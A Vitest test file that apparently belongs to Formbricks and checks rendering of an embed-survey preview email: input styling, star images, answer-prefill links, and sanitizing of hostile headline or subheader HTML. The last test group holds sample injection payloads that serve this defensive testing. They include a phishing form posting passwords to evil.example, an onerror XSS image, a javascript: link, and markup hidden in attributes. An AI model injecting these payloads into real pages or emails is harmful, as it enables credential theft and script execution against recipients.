import type { TFunction } from "i18next";
import { describe, expect, test } from "vitest";
import { t as mockT } from "@formbricks/email/src/lib/mock-translate";
import { TSurveyElementTypeEnum } from "@formbricks/types/surveys/elements";
import { mixColor } from "@/lib/utils/colors";
import { getPreviewEmailTemplateHtml } from "@/modules/email/components/preview-email-template";
import {
  EMBED_SURVEY_PREVIEW_CHOICE_IDS,
  EMBED_SURVEY_PREVIEW_LOCALE,
  EMBED_SURVEY_PREVIEW_OPEN_TEXT_PLACEHOLDER,
  EMBED_SURVEY_PREVIEW_QUESTION_ID,
  EMBED_SURVEY_PREVIEW_STYLING,
  EMBED_SURVEY_PREVIEW_SURVEY_URL,
  createEmbedSurveyPreviewEmailSurvey,
} from "@/modules/email/fixtures/embed-survey-preview-email-fixture";
import { extractEmailBodyFragment } from "@/modules/email/lib/email-body-fragment";

const mockPreviewT = mockT as unknown as TFunction;

const decodeSerializedHrefEntities = (html: string) => html.replaceAll("&amp;", "&");

describe("renderEmbedSurveyPreviewEmail", () => {
  test("matches survey OpenText input sizing and placeholder opacity", async () => {
    const singleLineSurvey = createEmbedSurveyPreviewEmailSurvey(TSurveyElementTypeEnum.OpenText);
    const openTextQuestion = singleLineSurvey.blocks[0].elements[0];

    if (openTextQuestion.type !== TSurveyElementTypeEnum.OpenText) {
      throw new Error("Expected open text question fixture");
    }

    openTextQuestion.headline = {
      default:
        '<p class="fb-editor-paragraph" dir="ltr"><span style="white-space: pre-wrap;">Open text block</span></p>',
    };
    openTextQuestion.longAnswer = false;

    const openTextStyling = {
      ...EMBED_SURVEY_PREVIEW_STYLING,
      inputBgColor: { light: "#fcedf0" },
      inputTextColor: { light: "#901629" },
      inputPlaceholderOpacity: 0.5,
      inputHeight: 20,
    };
    const expectedPlaceholderColor = mixColor(mixColor("#901629", "#ffffff", 0.3), "#fcedf0", 0.5);
    const singleLineHtml = await getPreviewEmailTemplateHtml(
      singleLineSurvey,
      EMBED_SURVEY_PREVIEW_SURVEY_URL,
      openTextStyling,
      EMBED_SURVEY_PREVIEW_LOCALE,
      mockPreviewT,
      "preview"
    );
    const singleLineFragment = extractEmailBodyFragment(singleLineHtml);

    expect(singleLineFragment).toContain(EMBED_SURVEY_PREVIEW_OPEN_TEXT_PLACEHOLDER);
    expect(singleLineFragment).toContain('class="fb-editor-paragraph" dir="ltr" style="margin:0"');
    expect(singleLineFragment).toContain("min-height:20px");
    expect(singleLineFragment).toContain(`color:${expectedPlaceholderColor} !important`);
    expect(singleLineFragment).toContain("text-decoration:none !important");
    expect(singleLineFragment).toContain("background-color:#fcedf0 !important");
    expect(singleLineFragment).toMatch(
      /<div\b[^>]*style="[^"]*background-color:#fcedf0 !important[^"]*border-radius:8px[^"]*overflow:hidden[^"]*padding:8px 8px/
    );
    expect(singleLineFragment).toContain("overflow:hidden");
    expect(singleLineFragment).toContain("padding:8px 8px");
    expect(singleLineFragment).not.toMatch(/<td\b[^>]*bgcolor="#fcedf0"/);
    expect(singleLineFragment).toMatch(/<a\b[\s\S]*?>\s*<span\b/i);
    expect(singleLineFragment).toContain(`>${EMBED_SURVEY_PREVIEW_OPEN_TEXT_PLACEHOLDER}</span`);
    expect(singleLineFragment).not.toMatch(/<a\b[^>]*>\s*<p\b/i);
    expect(singleLineFragment).not.toMatch(/<a\b[^>]*border:1px solid/i);
    expect(singleLineFragment).not.toContain("min-height:64px");

    openTextQuestion.longAnswer = true;

    const longAnswerHtml = await getPreviewEmailTemplateHtml(
      singleLineSurvey,
      EMBED_SURVEY_PREVIEW_SURVEY_URL,
      openTextStyling,
      EMBED_SURVEY_PREVIEW_LOCALE,
      mockPreviewT,
      "preview"
    );
    const longAnswerFragment = extractEmailBodyFragment(longAnswerHtml);

    expect(longAnswerFragment).toContain("min-height:64px");
    expect(longAnswerFragment).toContain("background-color:#fcedf0 !important");
    expect(longAnswerFragment).toMatch(
      /<div\b[^>]*style="[^"]*background-color:#fcedf0 !important[^"]*border-radius:8px[^"]*overflow:hidden[^"]*padding:8px 8px/
    );
    expect(longAnswerFragment).toContain("overflow:hidden");
    expect(longAnswerFragment).toContain("padding:8px 8px");
    expect(longAnswerFragment).not.toMatch(/<td\b[^>]*bgcolor="#fcedf0"/);
    expect(longAnswerFragment).toContain("text-decoration:none !important");
    expect(longAnswerFragment).toMatch(/<a\b[\s\S]*?>\s*<span\b/i);
    expect(longAnswerFragment).toContain(`>${EMBED_SURVEY_PREVIEW_OPEN_TEXT_PLACEHOLDER}</span`);
    expect(longAnswerFragment).not.toMatch(/<a\b[^>]*>\s*<p\b/i);
    expect(longAnswerFragment).not.toMatch(/<a\b[^>]*border:1px solid/i);
  });

  test("renders star ratings as hosted images instead of inline SVG or emoji", async () => {
    const starRatingSurvey = createEmbedSurveyPreviewEmailSurvey(TSurveyElementTypeEnum.Rating);
    const ratingQuestion = starRatingSurvey.blocks[0].elements[0];

    if (ratingQuestion.type !== TSurveyElementTypeEnum.Rating) {
      throw new Error("Expected rating question fixture");
    }

    ratingQuestion.scale = "star";
    ratingQuestion.isColorCodingEnabled = false;

    const starRatingHtml = await getPreviewEmailTemplateHtml(
      starRatingSurvey,
      EMBED_SURVEY_PREVIEW_SURVEY_URL,
      EMBED_SURVEY_PREVIEW_STYLING,
      EMBED_SURVEY_PREVIEW_LOCALE,
      mockPreviewT,
      "preview"
    );
    const starRatingFragment = extractEmailBodyFragment(starRatingHtml);

    // Gmail and Outlook strip <svg>, so the star glyph must be a hosted image.
    expect(starRatingFragment).toContain("/star-icons/star.png");
    expect(starRatingFragment).not.toContain("<svg");
    expect(starRatingFragment).not.toContain("⭐");
  });
});

// What the summary modal's Email embed shows a respondent to click: each link opens the survey in a new
// tab, and its input is drawn in the survey's own input background.
describe("preview email links", () => {
  const anchorAround = (html: string, text: string) => {
    const anchor = [...html.matchAll(/<a\b([^>]*)>([\s\S]*?)<\/a\s*>/g)].find(([, , content]) =>
      content.includes(text)
    );
    if (!anchor) throw new Error(`No link around ${text}`);
    const [, attributes, content] = anchor;
    return { attributes: decodeSerializedHrefEntities(attributes), content };
  };
  const tintedStyling = { ...EMBED_SURVEY_PREVIEW_STYLING, inputBgColor: { light: "#edf0f9" } };
  const renderFragment = async (type: TSurveyElementTypeEnum) =>
    extractEmailBodyFragment(
      await getPreviewEmailTemplateHtml(
        createEmbedSurveyPreviewEmailSurvey(type),
        EMBED_SURVEY_PREVIEW_SURVEY_URL,
        tintedStyling,
        EMBED_SURVEY_PREVIEW_LOCALE,
        mockPreviewT,
        "preview"
      )
    );

  test("an option is a card link that prefills its answer, styled like the survey's options", async () => {
    const apples = anchorAround(await renderFragment(TSurveyElementTypeEnum.MultipleChoiceMulti), "Apples");

    expect(apples.attributes).toContain('target="_blank"');
    expect(apples.attributes).toContain(
      `preview=true&${EMBED_SURVEY_PREVIEW_QUESTION_ID}=${EMBED_SURVEY_PREVIEW_CHOICE_IDS.apples}&skipPrefilled=true`
    );
    expect(apples.attributes).toContain("background-color:#edf0f9 !important");
    expect(apples.attributes).toContain("border-radius:8px");
    expect(apples.attributes).toContain("padding-top:16px");
    expect(apples.attributes).toMatch(/font-family:Inter/);
    // The checkbox in front of the label.
    expect(apples.content).toMatch(/<span[^>]*style="[^"]*height:1rem[^"]*border-radius:0.25rem/);
  });

  // An open text question has no answer to prefill, so its whole input opens the survey instead.
  test("a non-option question stays one link to the survey, without prefilling", async () => {
    const fragment = await renderFragment(TSurveyElementTypeEnum.OpenText);
    const input = anchorAround(fragment, EMBED_SURVEY_PREVIEW_OPEN_TEXT_PLACEHOLDER);

    expect(input.attributes).toContain('target="_blank"');
    expect(input.attributes).toContain(`href="${EMBED_SURVEY_PREVIEW_SURVEY_URL}?preview=true"`);
    expect(input.attributes).not.toContain("skipPrefilled");
    expect(fragment).toMatch(
      /<div\b[^>]*style="[^"]*background-color:#edf0f9 !important[^"]*border-radius:8px[^"]*padding:8px 8px[^"]*"[^>]*>\s*<a\b/
    );
  });
});

// The sanitized headline is safe on its own, but two later steps scan the rendered email as a string:
// react-email's `render` drops the first `<!DOCTYPE…>` it finds, and `extractEmailBodyFragment` cuts
// between the first `<body` and the next `</body>`. Markup left inside an attribute value turns live
// after either one, so no part of these payloads may reach the email, not even inside an attribute.
describe("preview email with a hostile headline or subheader", () => {
  const phishing =
    "<img src=x onerror=alert(1)><form action=https://evil.example><input name=password><button>Log in</button></form>";

  const renderWith = (field: "headline" | "subheader", html: string) => {
    const survey = createEmbedSurveyPreviewEmailSurvey(TSurveyElementTypeEnum.OpenText);
    const element = survey.blocks[0].elements[0];
    element.headline = { default: field === "headline" ? html : "Question" };
    element.subheader = { default: field === "subheader" ? html : "Details" };

    return getPreviewEmailTemplateHtml(
      survey,
      EMBED_SURVEY_PREVIEW_SURVEY_URL,
      EMBED_SURVEY_PREVIEW_STYLING,
      EMBED_SURVEY_PREVIEW_LOCALE,
      mockPreviewT,
      "preview"
    );
  };

  const phishingParts = ["<img", "onerror", "<form", "<input", "<button", "evil.example"];

  test.each([
    [
      "a form",
      '<p>Hi</p><form action="https://evil.example/steal"><input name="password"><button>Log in</button></form>',
      ["<form", "<input", "<button", "evil.example"],
    ],
    ["an image with an error handler", '<p>Photo</p><img src="x" onerror="alert(1)">', ["<img", "onerror"]],
    ["a javascript: link", '<p><a href="javascript:alert(1)">click</a></p>', ["javascript:"]],
    ["an inline style", '<p><span style="position:fixed;top:0">covered</span></p>', ["position:fixed"]],
    ["markup hidden in a class", `<p class="<body>${phishing}">a</p><p class="</body>">b</p>`, phishingParts],
    [
      "markup hidden in a data attribute",
      `<p data-a="<body>${phishing}">a</p><p data-a="</body>">b</p>`,
      phishingParts,
    ],
    [
      "markup hidden in an aria attribute",
      `<p aria-label="<body>${phishing}">a</p><p aria-label="</body>">b</p>`,
      phishingParts,
    ],
    ["a doctype hidden in a class", `<p class="X<!DOCTYPE">a</p><p class="${phishing}">b</p>`, phishingParts],
  ])("keeps %s out of the email", async (_case, html, forbidden) => {
    for (const field of ["headline", "subheader"] as const) {
      const document = await renderWith(field, html);

      for (const output of [document, extractEmailBodyFragment(document)]) {
        for (const fragment of forbidden) {
          expect(output).not.toContain(fragment);
        }
      }
    }
  });

  test("keeps the editor's bold, italics, lists and links", async () => {
    const html =
      '<p class="fb-editor-paragraph"><b><strong class="fb-editor-text-bold">Bold</strong></b> ' +
      '<i><em class="fb-editor-text-italic">italic</em></i> ' +
      '<a href="https://formbricks.com/docs" target="_blank" rel="noopener">link</a></p>' +
      '<ul class="fb-editor-list-ul"><li class="fb-editor-listitem" value="1">item</li></ul>';

    for (const field of ["headline", "subheader"] as const) {
      const document = await renderWith(field, html);

      for (const output of [document, extractEmailBodyFragment(document)]) {
        // `render` pretty-prints, so compare without the whitespace it adds.
        const compact = output.replaceAll(/\s+/g, "");
        for (const kept of [
          ">Bold</strong>",
          ">italic</em>",
          'href="https://formbricks.com/docs"',
          ">item</li>",
        ]) {
          expect(compact).toContain(kept);
        }
      }
    }
  });
});
